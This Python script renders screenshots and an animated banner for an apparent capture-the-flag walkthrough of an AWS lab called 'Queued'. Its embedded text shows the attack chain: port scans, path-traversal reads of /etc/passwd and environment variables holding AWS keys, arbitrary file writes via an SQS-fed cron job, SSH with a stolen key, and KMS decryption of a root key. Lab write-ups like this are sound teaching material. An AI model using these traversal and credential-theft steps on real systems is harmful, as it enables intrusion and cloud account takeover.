#!/usr/bin/env python3
"""Build walkthrough visuals from real captured output.
Screenshots are rendered HTML -> PNG with headless Chromium.
Banner is a hand-drawn animated GIF with Pillow.
"""
import os, subprocess, html
from PIL import Image, ImageDraw, ImageFont

BASE = os.path.dirname(os.path.abspath(__file__))
A = os.path.join(BASE, "assets")
os.makedirs(A, exist_ok=True)

CARD = """
<!doctype html><html><head><meta charset="utf-8"><style>
html,body{{margin:0;padding:0;background:#0b0f14;}}
.card{{width:1100px;background:#0d1117;border:1px solid #30363d;border-radius:12px;overflow:hidden;margin:0;}}
.bar{{height:40px;background:#161b22;display:flex;align-items:center;padding:0 16px;gap:9px;border-bottom:1px solid #30363d;}}
.dot{{width:13px;height:13px;border-radius:50%;}}
.t{{margin-left:14px;color:#8b949e;font:13px 'DejaVu Sans Mono',monospace;}}
pre{{margin:0;padding:22px 24px;font:15px/1.6 'DejaVu Sans Mono',monospace;color:#c9d1d9;white-space:pre-wrap;word-break:break-word;}}
.p{{color:#7ee787;font-weight:bold;}} .c{{color:#79c0ff;}}
.g{{color:#8b949e;}} .r{{color:#ff7b72;font-weight:bold;}}
.y{{color:#e3b341;}} .f{{color:#d2a8ff;font-weight:bold;}}
.w{{color:#ffffff;font-weight:bold;}}
</style></head><body>
<div class="card">
 <div class="bar"><span class="dot" style="background:#ff5f56"></span>
 <span class="dot" style="background:#ffbd2e"></span>
 <span class="dot" style="background:#27c93f"></span>
 <span class="t">{title}</span></div>
<pre>{body}</pre>
</div></body></html>
"""

SHOTS = [
("01_recon", "phase 1-2 // reachability + services", """
<span class="g"># ICMP is filtered (normal for an AWS security group)</span>
<span class="p">$</span> <span class="c">ping -c 4 54.160.61.233</span>
4 packets transmitted, 0 received, 100% packet loss

<span class="p">$</span> <span class="c">nmap -Pn -T4 --top-ports 200 --open 54.160.61.233</span>
22/tcp   open  ssh
8080/tcp open  http-proxy

<span class="p">$</span> <span class="c">nmap -Pn -sV -sC -p22,8080 54.160.61.233</span>
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20
8080/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.12.3)
<span class="y">|_http-title: Nyan CMS \u2661 Home</span>
<hr>
<span class="p">$</span> <span class="c">nmap -Pn -sS -p- -T4 --min-rate 4000 --open 54.160.61.233</span>
<span class="w">PORT     STATE SERVICE</span>
<span class="r">22/tcp   open  ssh</span>
<span class="r">8080/tcp open  http-proxy</span>
""" .replace("<hr>", "")),

("02_lfi", "phase 4 // local file inclusion in the editor", """
<span class="p">$</span> <span class="c">curl 'http://54.160.61.233:8080/editor?file=../../../../etc/passwd'</span>
HTTP 200
root:x:0:0:root:/root:/bin/bash
...
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
<span class="r">gregor:x:1001:1001::/home/gregor:/bin/bash</span>

<span class="p">$</span> <span class="c">curl 'http://54.160.61.233:8080/editor?file=/proc/self/environ'</span>
USER=www-data
HOME=/var/www
<span class="y">AWS_ACCESS_KEY_ID=AKIA****************</span>
<span class="y">AWS_SECRET_ACCESS_KEY=[REDACTED-AWS-SECRET]</span>
AWS_DEFAULT_REGION=us-east-1

<span class="g"># the editor also WRITES files as www-data (traversal confirmed)</span>
<span class="p">$</span> <span class="c">curl -X POST .../editor -d filename=../../../../tmp/x.txt -d content=OK</span>
HTTP 302  ->  /tmp/x.txt = "OK"
"""),

("03_sqs", "phase 6 // the 'queued' write primitive", """
<span class="p">$</span> <span class="c">cat /opt/report.sh</span>
report=$(aws sqs receive-message \\
    --queue-url 'https://sqs.us-east-1.amazonaws.com/162975888393/reports' ...)
filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)
<span class="r">echo "$content" > "/home/gregor/reports/$filename"</span>

<span class="g"># crontab: */1 * * * * gregor /bin/bash /opt/report.sh</span>
<span class="p">$</span> <span class="c">python3 send.py   # filename=../../../../tmp/q_probe.txt</span>
sent: 55af52ac-067f-4ef3-872e-04ad9a4b66f2

<span class="p">$</span> <span class="c">curl '.../editor?file=/tmp/q_probe.txt'</span>
<span class="w">QUEUE-WRITE-OK-12345</span>   <span class="p">&lt;- arbitrary write as gregor CONFIRMED</span>
"""),

("04_user", "phase 6 // foothold as gregor + user flag", """
<span class="p">$</span> <span class="c">ssh -i gregor_key gregor@54.160.61.233</span>
uid=1001(gregor) gid=1001(gregor) groups=1001(gregor)
ip-10-20-1-223

<span class="p">$</span> <span class="c">cat ~/user.txt</span>
<span class="w">6455efc98c9902567ebaccc61dc17124</span>

<span class="p">$</span> <span class="c">cat ~/.aws/credentials</span>
aws_access_key_id=AKIA****************
aws_secret_access_key=[REDACTED-AWS-SECRET]
"""),

("05_cloud", "phase 7 // cloud pivot: S3 backup + KMS", """
<span class="p">$</span> <span class="c">aws s3 ls</span>
2026-12-14 13:20:04 <span class="y">backups-53584fc8</span>

<span class="p">$</span> <span class="c">aws s3 ls s3://backups-53584fc8</span>
<span class="y">access.enc</span>
nyan-cms/nyan-cms-build.zip

<span class="p">$</span> <span class="c">cat access.enc</span>
{"CiphertextBlob":"AQICAHgV...","EncryptionAlgorithm":"SYMMETRIC_DEFAULT",
 "KeyId":"arn:aws:kms:us-east-1:162975888393:key/38264e5b-..."}

<span class="p">$</span> <span class="c">kms decrypt --ciphertext-blob fileb://access.enc</span>
<span class="w">-----BEGIN OPENSSH PRIVATE KEY-----</span>
<span class="g">[ root@queued private key - redacted in this document ]</span>
<span class="w">-----END OPENSSH PRIVATE KEY-----</span>
"""),

("06_root", "phase 8 // root + root flag", """
<span class="p">$</span> <span class="c">ssh -i root_key root@54.160.61.233</span>
uid=0(root) gid=0(root) groups=0(root)
ip-10-20-1-223

<span class="p">$</span> <span class="c">cat /root/root.txt</span>
<span class="w">f33109e01d99d64775459d1dd41d593e</span>

<span class="g"># both objectives complete</span>
"""),

("07_cleanup", "phase 9 // cleanup + verification", """
<span class="p">$</span> <span class="c">python3 sqs_clean.py</span>
pass 4 {'ApproximateNumberOfMessages': '0',
        'ApproximateNumberOfMessagesNotVisible': '0'}

<span class="p">$</span> <span class="c">rm -f /home/gregor/.ssh/authorized_keys</span>
<span class="p">$</span> <span class="c">rm -f /opt/nyan-cms/content/probe1.html</span>
<span class="p">$</span> <span class="c">rm -f /tmp/q_probe.txt /tmp/queued_probe.txt</span>

<span class="g"># .ssh directory restored to empty, content/ holds only test.html</span>
"""),
]

def make_shots():
    for name, title, body in SHOTS:
        doc = CARD.format(title=html.escape(title), body=body)
        hp = os.path.join(A, name + ".html")
        open(hp, "w").write(doc)
        lines = body.count("\n") + 1
        height = 40 + 44 + lines * 24 + 40
        png = os.path.join(A, name + ".png")
        cmd = ["chromium", "--headless", "--no-sandbox", "--disable-gpu",
               "--hide-scrollbars", "--force-device-scale-factor=2",
               f"--window-size=1140,{height}", f"--screenshot={png}",
               "file://" + hp]
        r = subprocess.run(cmd, capture_output=True, text=True)
        ok = os.path.exists(png)
        print(name, "->", "ok" if ok else "FAIL", r.stderr.strip()[-120:] if not ok else "")

def make_banner():
    W, H, N = 1000, 260, 36
    frames = []
    fbig = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf", 74)
    fsub = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf", 20)
    fsm  = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf", 16)
    fflag= ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf", 15)
    for i in range(N):
        im = Image.new("RGB", (W, H), (11, 15, 20))
        d = ImageDraw.Draw(im)
        # animated gradient backdrop
        for x in range(0, W, 4):
            t = (x / W + i / N) % 1.0
            r = int(20 + 30 * abs((t * 2) % 1 - .5))
            g = int(18 + 45 * abs((t * 3) % 1 - .5))
            b = int(34 + 55 * abs((t * 1.3) % 1 - .5))
            d.line([(x, 0), (x, H)], fill=(r, g, b))
        # scan line
        sy = int((i / N) * H)
        d.line([(0, sy), (W, sy)], fill=(40, 60, 85))
        # hearts
        pulse = 2 + int(2 * abs(((i % 18) / 9.0) - 1))
        for j, hx in enumerate([60, 150, 870, 940]):
            rr = 5 + (pulse if j % 2 == 0 else 1)
            d.ellipse([hx - rr, 40 - rr, hx + rr, 40 + rr], fill=(245, 184, 208))
        # title
        d.text((54, 66), "QUEUED", font=fbig, fill=(255, 255, 255))
        d.text((58, 150), "AWS Cloud Lab  //  Nyan CMS -> SQS -> root", font=fsub, fill=(210, 168, 255))
        d.text((58, 182), "user + root flags captured", font=fsm, fill=(126, 231, 135))
        # cursor blink
        if (i // 6) % 2 == 0:
            d.rectangle([316, 182, 324, 202], fill=(126, 231, 135))
        # right terminal card
        d.rounded_rectangle([590, 54, 946, 210], radius=10, outline=(48, 54, 61), width=2, fill=(13, 17, 23))
        d.rectangle([590, 54, 946, 80], fill=(22, 27, 34))
        for k, c in enumerate([(255, 95, 86), (255, 189, 46), (39, 201, 63)]):
            d.ellipse([604 + k * 20, 62, 614 + k * 20, 72], fill=c)
        d.text((616, 96), "$ whoami", font=fflag, fill=(121, 192, 255))
        d.text((616, 120), "root", font=fflag, fill=(255, 255, 255))
        d.text((616, 150), "user 6455efc9...", font=fflag, fill=(126, 231, 135))
        d.text((616, 174), "root f33109e0...", font=fflag, fill=(255, 123, 114))
        frames.append(im)
    gif = os.path.join(A, "banner.gif")
    frames[0].save(gif, save_all=True, append_images=frames[1:], duration=90, loop=0, optimize=True)
    frames[0].save(os.path.join(A, "banner.png"))
    print("banner.gif", os.path.getsize(gif), "bytes")

def make_svg():
    svg = '''<svg xmlns="http://www.w3.org/2000/svg" width="1000" height="260" viewBox="0 0 1000 260">
<defs><linearGradient id="g" x1="0" y1="0" x2="1" y2="1">
<stop offset="0" stop-color="#0b0f14"/><stop offset=".5" stop-color="#141a2e"/><stop offset="1" stop-color="#1a1030"/>
</linearGradient>
<style>
@keyframes pulse{0%,100%{opacity:.35;transform:scale(1)}50%{opacity:1;transform:scale(1.35)}}
@keyframes blink{0%,49%{opacity:1}50%,100%{opacity:0}}
@keyframes slide{0%{transform:translateX(-1000px)}100%{transform:translateX(1000px)}}
.heart{animation:pulse 1.8s ease-in-out infinite;transform-origin:center}
.cur{animation:blink 1s step-end infinite}
.scan{animation:slide 6s linear infinite}
</style></defs>
<rect width="1000" height="260" fill="url(#g)"/>
<rect class="scan" y="120" width="120" height="3" fill="#2a3b55" opacity=".7"/>
<text x="56" y="136" font-family="DejaVu Sans Mono,monospace" font-size="74" font-weight="bold" fill="#fff">QUEUED</text>
<text x="58" y="176" font-family="DejaVu Sans Mono,monospace" font-size="20" fill="#d2a8ff">AWS Cloud Lab // Nyan CMS -&gt; SQS -&gt; root</text>
<text x="58" y="206" font-family="DejaVu Sans Mono,monospace" font-size="16" fill="#7ee787">user + root flags captured</text>
<circle class="heart" cx="60" cy="40" r="7" fill="#f5b8d0"/>
<circle class="heart" cx="150" cy="40" r="7" fill="#f5b8d0" style="animation-delay:.4s"/>
<circle class="heart" cx="880" cy="40" r="7" fill="#f5b8d0" style="animation-delay:.8s"/>
<rect x="590" y="54" width="356" height="156" rx="10" fill="#0d1117" stroke="#30363d"/>
<rect x="590" y="54" width="356" height="26" fill="#161b22"/>
<circle cx="609" cy="67" r="5" fill="#ff5f56"/><circle cx="629" cy="67" r="5" fill="#ffbd2e"/><circle cx="649" cy="67" r="5" fill="#27c93f"/>
<text x="614" y="106" font-family="DejaVu Sans Mono,monospace" font-size="15" fill="#79c0ff">$ whoami</text>
<text x="614" y="130" font-family="DejaVu Sans Mono,monospace" font-size="15" fill="#fff">root</text>
<text x="614" y="158" font-family="DejaVu Sans Mono,monospace" font-size="15" fill="#7ee787">user 6455efc9...</text>
<text x="614" y="182" font-family="DejaVu Sans Mono,monospace" font-size="15" fill="#ff7b72">root f33109e0...</text>
<rect class="cur" x="775" y="168" width="9" height="18" fill="#7ee787"/>
</svg>'''
    open(os.path.join(A, "banner.svg"), "w").write(svg)
    print("banner.svg written")

if __name__ == "__main__":
    make_shots()
    make_banner()
    make_svg()
